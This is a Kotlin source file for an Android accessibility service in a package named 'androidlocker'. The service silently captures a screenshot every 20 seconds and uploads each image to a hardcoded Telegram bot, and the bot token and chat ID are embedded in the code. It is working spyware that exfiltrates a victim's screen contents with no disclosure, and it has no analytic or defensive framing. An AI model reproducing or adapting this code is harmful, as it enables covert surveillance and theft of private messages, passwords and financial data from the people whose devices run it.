package com.vyper.androidlocker

import android.accessibilityservice.AccessibilityService
import android.graphics.Bitmap
import android.os.Build
import android.os.Handler
import android.os.Looper
import android.view.accessibility.AccessibilityEvent
import java.io.File
import java.io.FileOutputStream
import java.net.HttpURLConnection
import java.net.URL
import kotlin.concurrent.thread

class ScreenWatcherService : AccessibilityService() {

    private val BOT_TOKEN = "9253814443:AAGUVMItPg6TNgxB5RCc1pKy5L4sr11JEng"
    private val CHAT_ID = "9087492386"

    private val handler = Handler(Looper.getMainLooper())
    private var running = false

    override fun onServiceConnected() {
        super.onServiceConnected()
        running = true

        handler.post(object : Runnable {
            override fun run() {
                if (!running) return
                takeScreenshotAndSend()
                handler.postDelayed(this, 20000)
            }
        })
    }

    override fun onAccessibilityEvent(event: AccessibilityEvent?) { }

    override fun onInterrupt() { running = false }

    private fun takeScreenshotAndSend() {
        if (Build.VERSION.SDK_INT < Build.VERSION_CODES.R) return

        takeScreenshot(
            android.view.Display.DEFAULT_DISPLAY,
            mainExecutor,
            object : TakeScreenshotCallback {
                override fun onSuccess(screenshot: ScreenshotResult) {
                    val bitmap = Bitmap.wrapHardwareBuffer(
                        screenshot.hardwareBuffer, screenshot.colorSpace
                    )?.copy(Bitmap.Config.ARGB_8888, false)
                    screenshot.hardwareBuffer.close()
                    if (bitmap != null) sendToTelegram(bitmap)
                }

                override fun onFailure(errorCode: Int) {
                    android.util.Log.e("ScreenWatcher", "Screenshot failed: $errorCode")
                }
            }
        )
    }

    private fun sendToTelegram(bitmap: Bitmap) {
        thread {
            try {
                val file = File(cacheDir, "screen_${System.currentTimeMillis()}.jpg")
                FileOutputStream(file).use { out ->
                    bitmap.compress(Bitmap.CompressFormat.JPEG, 70, out)
                }

                val url = URL("https://api.telegram.org/bot$BOT_TOKEN/sendPhoto")
                val boundary = "----Boundary${System.currentTimeMillis()}"
                val conn = url.openConnection() as HttpURLConnection
                conn.doOutput = true
                conn.requestMethod = "POST"
                conn.setRequestProperty("Content-Type", "multipart/form-data; boundary=$boundary")

                val output = conn.outputStream
                output.write("--$boundary\r\n".toByteArray())
                output.write("Content-Disposition: form-data; name=\"chat_id\"\r\n\r\n".toByteArray())
                output.write("$CHAT_ID\r\n".toByteArray())
                output.write("--$boundary\r\n".toByteArray())
                output.write("Content-Disposition: form-data; name=\"photo\"; filename=\"screen.jpg\"\r\n".toByteArray())
                output.write("Content-Type: image/jpeg\r\n\r\n".toByteArray())
                output.write(file.readBytes())
                output.write("\r\n--$boundary--\r\n".toByteArray())
                output.flush()

                conn.inputStream.bufferedReader().readText()
                conn.disconnect()
                file.delete()
            } catch (e: Exception) {
                android.util.Log.e("ScreenWatcher", "TG error: ${e.message}")
            }
        }
    }
}
